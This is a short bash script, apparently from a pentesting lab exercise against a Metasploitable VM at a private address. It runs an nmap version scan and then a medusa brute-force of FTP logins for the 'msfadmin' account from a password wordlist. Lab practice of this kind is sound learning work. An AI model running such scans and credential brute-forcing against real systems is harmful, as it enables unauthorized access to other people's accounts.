#!/bin/bash

echo "Descoberta"

nmap -sV 192.168.56.101

echo "FTP"

medusa -h 192.168.56.101 \
-u msfadmin \
-P ../wordlists/senhas.txt \
-M ftp
